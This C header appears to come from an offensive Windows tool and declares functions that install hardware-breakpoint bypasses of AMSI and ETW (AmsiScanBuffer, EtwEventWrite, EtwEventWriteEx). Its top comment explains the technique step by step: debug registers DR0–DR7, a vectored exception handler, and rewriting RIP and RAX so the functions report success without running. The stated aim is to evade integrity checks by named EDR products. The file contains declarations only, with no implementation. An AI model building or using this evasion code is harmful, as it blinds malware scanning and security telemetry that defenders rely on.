/**
 * Hardware Breakpoint AMSI/ETW Bypass (Module 2)
 *
 * Uses CPU debug registers (DR0-DR3) + a Vectored Exception Handler to
 * intercept AmsiScanBuffer and EtwEventWrite WITHOUT patching any memory.
 *
 * Why this matters:
 * - EDR integrity scanners (CrowdStrike, SentinelOne) periodically check
 *   if AMSI/ETW function prologues are modified (looking for 0xC3/0x90 patches)
 * - Hardware breakpoints live in CPU registers, not in process memory
 * - The DLL bytes remain completely untouched -- passes all integrity checks
 *
 * Technique:
 * 1. Register VEH via AddVectoredExceptionHandler (first-chance handler)
 * 2. Set DR0 = AmsiScanBuffer address, DR1 = EtwEventWrite address
 * 3. Configure DR7 for execution breakpoints on DR0 and DR1
 * 4. When CPU hits breakpoint -> VEH fires -> EXCEPTION_SINGLE_STEP
 * 5. VEH modifies RIP to skip past function, sets RAX = S_OK (0)
 * 6. Function "returned success" without executing a single instruction
 *
 * Build: compiled via cc crate by build.rs into ztl_native_v2 static lib.
 */

#ifndef HWBP_BYPASS_H
#define HWBP_BYPASS_H

#ifdef _WIN32

#include <stdint.h>

#ifdef __cplusplus
extern "C" {
#endif

/**
 * Install hardware breakpoint bypass for AmsiScanBuffer.
 *
 * Sets DR0 to the address of AmsiScanBuffer and configures DR7
 * for an execution breakpoint. Registers a VEH if not already done.
 *
 * Returns 0 on success, -1 if amsi.dll not loaded (good -- no AMSI),
 * -2 if function not found, -3 if thread context op failed.
 */
int hwbp_install_amsi_bypass(void);

/**
 * Install hardware breakpoint bypass for EtwEventWrite.
 *
 * Sets DR1 to the address of EtwEventWrite and configures DR7.
 * Registers a VEH if not already done.
 *
 * Returns 0 on success, -1 if ntdll not found (should never happen),
 * -2 if function not found, -3 if thread context op failed.
 */
int hwbp_install_etw_bypass(void);

/**
 * Install hardware breakpoint bypass for EtwEventWriteEx.
 *
 * Sets DR2 to the address of EtwEventWriteEx and configures DR7.
 *
 * Returns 0 on success, negative on failure.
 */
int hwbp_install_etw_ex_bypass(void);

/**
 * Remove all hardware breakpoints and unregister VEH.
 *
 * Clears DR0-DR3 and DR7, removes the vectored exception handler.
 * Safe to call multiple times.
 */
void hwbp_remove_all(void);

/**
 * Check if hardware breakpoint bypass is active.
 *
 * Returns a bitmask:
 *   bit 0 = AMSI bypass active
 *   bit 1 = ETW bypass active
 *   bit 2 = ETW Ex bypass active
 *   0 = nothing active
 */
int hwbp_get_status(void);

#ifdef __cplusplus
}
#endif

#endif /* _WIN32 */
#endif /* HWBP_BYPASS_H */
